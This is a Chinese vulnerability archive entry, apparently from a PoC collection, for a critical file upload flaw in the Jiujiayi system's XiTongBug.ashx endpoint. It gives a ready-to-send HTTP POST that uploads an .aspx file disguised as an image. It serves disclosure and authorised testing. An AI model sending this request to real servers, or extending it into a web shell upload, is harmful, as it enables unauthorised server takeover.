---
title: 九佳易 XiTongBug.ashx 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 九佳易XiTongBug
published: '2025-11-28'
poc: Public
language: http
source: https://gobysec.net/updates#Jiujiayi
biupoc_url: https://poc.biu.life/ti/VHbQg72KSRQrehFlX4caj6rp16vCplKNxIDH_4KUJg_rsbOYsYOvqZYE4_a6Qi2e9NPxRuygdfEruuPumelVY2E1lGp4yA
references:
- https://www.ddpoc.com/DVB-2025-10350.html
- https://www.gm7.org/archives/3327
- https://ddpoc.com/DVB-2026-10891.html
- https://www.gm7.org/archives/16936
- https://www.gm7.org/archives/32778
- https://download.xray.cool/vul/453vul.pdf
---

# 九佳易 XiTongBug.ashx 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VHbQg72KSRQrehFlX4caj6rp16vCplKNxIDH_4KUJg_rsbOYsYOvqZYE4_a6Qi2e9NPxRuygdfEruuPumelVY2E1lGp4yA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：九佳易XiTongBug
- **收录日期**：2025-11-28
- **PoC 状态**：Public

## 描述

九佳易系统中的 XiTongBug.ashx 存在文件上传漏洞，攻击者可能利用该漏洞上传恶意文件，从而获取服务器控制权限。

## PoC

```http
POST /XiTongBug.ashx HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:1.9.6.20) Gecko/ Firefox/3.6.14
Content-Length: 411
Accept: */*
Accept-Encoding: gzip, deflate, br
Connection: close
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryFfJZ4PlAZBixjELj

------WebKitFormBoundaryFfJZ4PlAZBixjELj
Content-Disposition: form-data; name="file"; filename="1.aspx"
Content-Type: image/jpeg

1
------WebKitFormBoundaryFfJZ4PlAZBixjELj--
```

独立文件：[`pocs/2025/2025_九佳易-xitongbug-ashx-文件上传漏洞.http`](../../pocs/2025/2025_九佳易-xitongbug-ashx-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Jiujiayi
- https://www.ddpoc.com/DVB-2025-10350.html
- https://www.gm7.org/archives/3327
- https://ddpoc.com/DVB-2026-10891.html
- https://www.gm7.org/archives/16936
- https://www.gm7.org/archives/32778
- https://download.xray.cool/vul/453vul.pdf
